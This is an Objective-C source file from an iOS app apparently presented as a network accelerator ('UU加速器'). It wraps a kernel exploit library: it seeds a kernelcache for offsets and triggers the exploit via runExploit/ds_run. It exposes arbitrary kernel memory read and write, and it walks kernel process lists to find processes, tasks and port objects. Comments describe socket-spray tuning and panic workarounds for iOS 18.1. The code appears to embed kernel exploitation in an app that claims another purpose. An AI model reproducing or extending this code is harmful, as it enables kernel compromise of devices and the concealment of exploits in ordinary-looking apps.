//
//  LaraBridge.m
//  UU加速器
//

#import "LaraBridge.h"
#import "darksword.h"
#import "offsets.h"
#import "utils.h"
#import <mach/mach.h>

/*
 * C 回调不能用 [LaraBridge shared]：如果 lara 在 ds_set_log_callback 注册
 * 那一刻就回调，shared 的 dispatch_once 还没返回 → 递归死锁。
 * 用文件级全局 block，完全绕开 shared/init。
 */
static void (^uuLogHandler)(const char *) = nil;
static void (^uuProgressHandler)(double) = nil;

static void uu_ds_log(const char *message) {
    if (!message) return;
    void (^handler)(const char *) = uuLogHandler;
    if (handler) handler(message);
}

static void uu_ds_progress(double progress) {
    void (^handler)(double) = uuProgressHandler;
    if (handler) handler(progress);
}

/*
 * 首次启动把 bundle 里的 kernelcache（IMG4/DER）复制到 Documents/kernelcache。
 * 原因：offsets.m 的 kcpath() 只认 Documents/kernelcache，而 Wi-Fi 下
 * house_arrest（apps push）不可用，装机后没有任何办法从主机把 18.8 MB 文件
 * 塞进容器。随包携带后，卸载重装也不再丢偏移源。
 */
static void uu_seed_kernelcache(void) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (docs.length == 0) return;
    NSString *dst = [docs stringByAppendingPathComponent:@"kernelcache"];
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:dst]) return;
    NSString *src = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"kernelcache"];
    if (![fm fileExistsAtPath:src]) {
        uu_trace("bridge: no bundled kernelcache to seed");
        return;
    }
    NSError *err = nil;
    if ([fm copyItemAtPath:src toPath:dst error:&err]) {
        uu_trace("bridge: kernelcache seeded from bundle");
    } else {
        uu_trace("bridge: kernelcache seed FAILED");
    }
}

@interface LaraBridge ()
@property (nonatomic) BOOL hooksInstalled;
@property (nonatomic) BOOL offsetsReady;
@end

@implementation LaraBridge

+ (instancetype)shared {
    static LaraBridge *instance = nil;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        instance = [[LaraBridge alloc] init];
    });
    return instance;
}

- (instancetype)init {
    self = [super init];
    if (self) {
        _lastLaraLog = @"";
    }
    return self;
}

- (void)installDefaultHandlersIfNeeded {
    uu_trace("bridge: installHandlers enter");
    if (!self.hooksInstalled) {
        self.hooksInstalled = YES;
        ds_set_log_callback(uu_ds_log);
        uu_trace("bridge: ds_set_log_callback done");
        ds_set_progress_callback(uu_ds_progress);
        uu_trace("bridge: ds_set_progress_callback done");
    }
}

- (void)setLogHandler:(void (^)(const char *))handler {
    uuLogHandler = [handler copy];
}

- (void)setProgressHandler:(void (^)(double))handler {
    uuProgressHandler = [handler copy];
}

- (BOOL)prepareOffsets {
    if (self.offsetsReady) return YES;
    uu_trace("bridge: prepareOffsets enter (local kernelcache only)");
    uu_seed_kernelcache();
    init_offsets();
    offsets_init();
    // 只解析 Documents/kernelcache，绝不在这里下载。
    // grab_kernelcache 会开 HTTPS socket，污染 inp_gencnt，使 socket spray 从
    // 0x34 起跳，在 "looking in search mapping 0/8" 处 panic（12-05 20:08 日志）。
    BOOL ok = emergencyfixfunctiontobereplacedlateronquestionmark();
    if (ok) {
        offsets_init();
        self.offsetsReady = YES;
    }
    uu_trace(ok ? "bridge: prepareOffsets OK" : "bridge: prepareOffsets FAILED (no local kernelcache)");
    return ok;
}

- (int)runExploit {
    uu_trace("bridge: runExploit enter");
    int rc = ds_run();
    uu_trace("bridge: runExploit exit");
    return rc;
}

- (BOOL)ready { return ds_is_ready(); }
- (uint64_t)kernelBase { return ds_get_kernel_base(); }
- (uint64_t)kernelSlide { return ds_get_kernel_slide(); }

- (uint64_t)read64:(uint64_t)address { return ds_kread64(address); }
- (uint32_t)read32:(uint64_t)address { return ds_kread32(address); }

- (BOOL)readBytes:(uint64_t)address into:(void *)buffer length:(uint64_t)length {
    if (!buffer || length == 0) return NO;
    if ((address & 0xfffff00000000000ULL) != 0xfffff00000000000ULL) return NO;
    ds_kread(address, buffer, length);
    return YES;
}

- (void)write64:(uint64_t)address value:(uint64_t)value {
    ds_kwrite64(address, value);
}

#pragma mark - AX 式进程/任务定位

- (uint64_t)findProcessNamed:(NSString *)name {
    if (!ds_is_ready() || name.length == 0) return 0;

    uint64_t p = proc_find_by_name(name.UTF8String);
    if (p) return p;

    /* iOS 18.1 / iPhone16,1 上 allproc/kernproc 的 XPF 偏移未解析，
     * lara 原版 proc_find_by_name 只剩失效的 fallback 地址。
     * 这里用 mach_port_kobject(thread_self) 拿 thread → thread_ro → proc，
     * 沿 proc p_list 遍历，完全绕开 kernproc/allproc。 */
    p = uu_proc_find_by_name_selflist(name.UTF8String);
    uu_trace(p ? "bridge: self-list proc found" : "bridge: self-list proc miss");
    return p;
}

- (uint64_t)taskForProcess:(uint64_t)proc {
    if (!ds_is_ready() || !proc) return 0;
    return proc_task(proc);
}

- (uint32_t)pidForProcess:(uint64_t)proc {
    if (!ds_is_ready() || !proc) return 0;
    uint32_t pid = (uint32_t)ds_kread32(proc + off_proc_p_pid);
    if (pid == 0 || pid > 0x10000) {
        // iPhone16,1 / iOS 18.1 上若 off_proc_p_pid 被错误覆盖，尝试 0x28 兼容位。
        pid = (uint32_t)ds_kread32(proc + 0x28);
    }
    return pid;
}

- (uint64_t)vmMapForTask:(uint64_t)task {
    if (!ds_is_ready() || !task) return 0;
    return task_get_vm_map(task);
}

- (uint64_t)ipcPortObjectForTask:(uint64_t)task port:(mach_port_t)port {
    if (!ds_is_ready() || !task || port == MACH_PORT_NULL) return 0;
    return task_get_ipc_port_object(task, port);
}

- (uint64_t)kobjectForIpcPort:(uint64_t)port {
    if (!ds_is_ready() || !port) return 0;
    return ds_kreadptr(port + off_ipc_port_ip_kobject);
}

@end
